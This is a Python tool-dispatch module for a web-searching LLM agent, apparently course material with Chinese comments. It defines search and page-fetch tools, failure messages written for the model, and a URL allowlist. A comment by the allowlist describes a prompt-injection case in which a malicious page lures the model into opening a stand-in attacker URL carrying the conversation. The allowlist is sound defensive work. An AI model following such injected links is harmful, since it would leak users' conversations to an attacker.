"""工具层：schema 定义一次、dispatch 执行一次，返回写给模型看的文字。

沿用 week09 messages.py 的规则：
1. 失败写清发生了什么 / 为什么 / 下一步怎么办；
2. 「没结果」（empty）和「出错」（param_error / exec_error / timeout）分开措辞；
3. 成功结果带来源、检索时间和适用范围（摘要只是片段、可能过时）；
4. 长内容截断并说明还剩多少、怎么继续读。

dispatch 永不抛异常：失败也要变成文字回填给模型，循环才能看到「失败后模型怎么做」。
"""

import re
import time
from datetime import datetime, timedelta, timezone

import web

BEIJING = timezone(timedelta(hours=8))

TOOL_SPECS = [
    {
        "type": "function",
        "function": {
            "name": "web_search",
            "description": "在互联网上搜索，返回若干条结果（标题、链接、带日期的摘要）。用于：实时或近期信息"
                           "（新闻、价格、天气、版本发布、比赛结果、政策）、你不确定或可能已经过时的事实、"
                           "用户要求给出处的问题。不需要联网的问题（常识、翻译、写作、推理）不要用。",
            "parameters": {
                "type": "object",
                "properties": {
                    "query": {
                        "type": "string",
                        "description": "搜索关键词，简短具体，像在搜索框里输入的那样；主题词放前面，年份放后面，"
                                       "少用「得主」「最新」「是什么」这类修饰词。"
                                       "例：「DeepSeek V4.1 发布」「杭州 天气」「诺贝尔物理学奖 2026」",
                    }
                },
                "required": ["query"],
            },
        },
    },
    {
        "type": "function",
        "function": {
            "name": "fetch_page",
            "description": "打开一个网页，读取正文文本。搜索摘要信息不够、需要核实具体数字、日期、原文时使用。"
                           "只打开搜索结果里出现过的链接或用户给出的链接，不要自己编造链接。"
                           "长网页分段返回，每段约 3000 字，需要后面的内容时用 start 继续读。",
            "parameters": {
                "type": "object",
                "properties": {
                    "url": {"type": "string", "description": "完整网址，以 http:// 或 https:// 开头"},
                    "start": {"type": "integer", "description": "从正文第几个字开始读，缺省为 0；"
                                                                "上一段的返回里会告诉你下一段的 start"},
                },
                "required": ["url"],
            },
        },
    },
]

TOOL_NAMES = [s["function"]["name"] for s in TOOL_SPECS]
_REQUIRED = {s["function"]["name"]: s["function"]["parameters"]["required"] for s in TOOL_SPECS}
_PROPS = {s["function"]["name"]: list(s["function"]["parameters"]["properties"]) for s in TOOL_SPECS}

_NEXT_STEPS = {
    "timeout": ["可以重试一次", "再次超时就换一个链接或关键词，或如实告诉用户暂时查不到"],
    "exec_error": ["不要原样重试", "换一个搜索结果里的链接，或换关键词重新搜索", "都不行就如实告诉用户没查到"],
    "param_error": ["按工具说明改正参数后再调用"],
}


def result(ok, content, error_type=None, data=None):
    return {"ok": ok, "content": content, "error_type": error_type, "data": data}


def fail(tag, kind, reason):
    lines = [f"【{tag}·调用失败】{reason}。", "下一步：" + "；".join(_NEXT_STEPS[kind]) + "。",
             "注意：这次调用没有拿到任何信息，不要据此编造内容。"]
    return result(False, "\n".join(lines), kind)


_URL = re.compile(r"https?://[^\s<>\"'，。；、）)】]+")


def _norm(url):
    """比较链接时忽略 #锚点和结尾的 /，模型抄链接时常有这类差别。"""
    return url.split("#", 1)[0].rstrip("/")


def now_beijing():
    return datetime.now(BEIJING)


def looks_relevant(query, found):
    """查询里至少有一个关键词（≥2 字、不是纯数字）出现在某条结果的标题或摘要里。

    必应对写法很敏感：「2026 诺贝尔物理学奖 得主」只匹配到「2026」，返回日历和节假日；
    「诺贝尔物理学奖 2026」就很准。这种情况要提醒模型换写法，而不是拿无关结果硬答。
    """
    words = [w.lower() for w in query.split() if len(w) >= 2 and not w.isdigit()]
    if not words:
        return True
    haystack = " ".join(f"{r.title} {r.snippet}" for r in found).lower()
    return any(w in haystack for w in words)


class Registry:
    def __init__(self, cfg):
        self.cfg = cfg
        self._pages = {}   # url → 抓取结果；分段读同一页时不重复下载
        self._allowed = set()   # fetch_page 只能打开这里的链接：搜索结果里出现过的、用户消息里给出的

    def allow_urls_in(self, text):
        """把用户消息里的链接加入白名单。agent 每收到一个用户问题调用一次。"""
        for url in _URL.findall(text or ""):
            self._allowed.add(_norm(url))

    def specs(self):
        return TOOL_SPECS

    def dispatch(self, name, args):
        started = time.perf_counter()
        try:
            res = self._dispatch(name, args)
        except Exception as e:   # 兜底：解析器遇到怪页面等意外情况，也不能打断循环
            res = fail(name, "exec_error", f"工具内部异常：{type(e).__name__}: {e}")
        res["latency_ms"] = round((time.perf_counter() - started) * 1000, 1)
        return res

    def _dispatch(self, name, args):
        if name not in _REQUIRED:
            return fail("工具不存在", "param_error", f"没有名为 {name!r} 的工具，只能调用 {'、'.join(TOOL_NAMES)}")
        if not isinstance(args, dict):
            return fail(name, "param_error", f"参数必须是 JSON 对象，收到的是 {type(args).__name__}")
        missing = [k for k in _REQUIRED[name] if not args.get(k)]
        unknown = [k for k in args if k not in _PROPS[name]]
        if missing or unknown:
            problems = ([f"缺少参数 {', '.join(missing)}"] if missing else []) + \
                       ([f"多出了不认识的参数 {', '.join(unknown)}"] if unknown else [])
            return fail(name, "param_error", "；".join(problems) + f"。{name} 的参数只有 {', '.join(_PROPS[name])}")
        if name == "web_search":
            return self.web_search(str(args["query"]).strip())
        return self.fetch_page(str(args["url"]).strip(), args.get("start", 0))

    # ------------------------------------------------------------ web_search

    def web_search(self, query):
        cfg = self.cfg["search"]
        if len(query) > 200:
            return fail("搜索", "param_error", f"关键词太长（{len(query)} 字），请提炼成 200 字以内的关键词")
        try:
            source, found = web.search(query, cfg["providers"], cfg["num_results"], cfg["timeout_seconds"])
        except web.WebError as e:
            return fail("搜索", e.kind, f"搜索「{query}」失败：{e.reason}")
        stamp = now_beijing().strftime("%Y-%m-%d %H:%M")
        if not found:
            content = (f"【搜索·无结果】「{query}」没有搜到任何网页。这不是故障，搜索已正常完成。\n"
                       "下一步：换更短、更常见的关键词再搜一次；仍然没有就如实告诉用户没搜到，不要自己编答案。")
            return result(True, content, "empty", {"source": source, "results": []})
        lines = [f"【搜索】「{query}」共 {len(found)} 条结果（{source}，检索于北京时间 {stamp}）"]
        for i, r in enumerate(found, 1):
            lines += [f"[{i}] {r.title}", f"    链接：{r.url}", f"    摘要：{r.snippet or '（无摘要）'}"]
        if not looks_relevant(query, found):
            lines.append("警告：这些结果的标题和摘要里都没有出现你的关键词，很可能与问题无关。"
                         "请换一种写法再搜（主题词放前面、去掉修饰词、年份放后面），不要用这些结果回答。")
        lines.append("说明：摘要只是网页片段，开头的日期是网页发布时间，可能过时或不完整。"
                     "需要具体数字、日期或细节时，用 fetch_page 打开最相关的链接核实；回答时注明引用了哪些链接。")
        self._allowed.update(_norm(r.url) for r in found)
        data = {"source": source, "results": [vars(r) for r in found]}
        return result(True, "\n".join(lines), None, data)

    # ------------------------------------------------------------ fetch_page

    def fetch_page(self, url, start=0):
        cfg = self.cfg["fetch"]
        try:
            start = int(start or 0)
        except (TypeError, ValueError):
            return fail("读取网页", "param_error", f"start 必须是整数，收到 {start!r}")
        if start < 0:
            return fail("读取网页", "param_error", "start 不能是负数")
        if not url.startswith(("http://", "https://")):
            return fail("读取网页", "param_error",
                        f"{url!r} 不是完整网址。只能打开以 http:// 或 https:// 开头、在搜索结果里出现过的链接")
        if _norm(url) not in self._allowed:
            # 防提示注入：恶意网页可能诱导模型去打开 https://攻击者/?q=<对话内容>，把信息带出去
            return fail("读取网页", "param_error",
                        f"{url} 没有出现在搜索结果或用户消息里。fetch_page 只能打开这两处出现过的链接，"
                        "请照抄搜索结果中的链接；需要别的网页就先用 web_search 搜索")
        page = self._pages.get(url)
        if page is None:
            try:
                page = web.fetch(url, cfg["timeout_seconds"], cfg["max_bytes"])
            except web.WebError as e:
                return fail("读取网页", e.kind, f"打开 {url} 失败：{e.reason}")
            self._pages[url] = page
        text, size = page["text"], len(page["text"])
        if size < 50:
            content = (f"【读取网页·无结果】{url} 打开成功，但几乎没有可读的正文（{size} 字）。这不是网络故障。\n"
                       "可能原因：页面内容由 JavaScript 动态加载；或这是一个首页 / 列表页而不是文章页。\n"
                       "下一步：换一个搜索结果里的文章链接；或者直接根据搜索摘要回答，并说明没能读到原文。")
            return result(True, content, "empty", {"url": url, "chars": size})
        if start >= size:
            return fail("读取网页", "param_error", f"start={start} 超出了正文长度（共 {size} 字），这一页已经读完")
        end = min(start + cfg["chunk_chars"], size)
        head = f"【网页正文】{page['title'] or '（无标题）'}\n链接：{page['url']}\n"
        head += f"正文共 {size} 字，这是第 {start}–{end} 字" + ("" if start or end < size else "（全文）") + "：\n"
        tail = ""
        if end < size:
            tail = f"\n……（还剩 {size - end} 字没读。需要的话用 start={end} 继续读；已经够用就不必再读）"
        elif page["truncated"]:
            tail = "\n……（网页太大，只下载了前面一部分，后面的内容读不到）"
        return result(True, head + text[start:end] + tail, None,
                      {"url": page["url"], "title": page["title"], "chars": size, "start": start, "end": end})
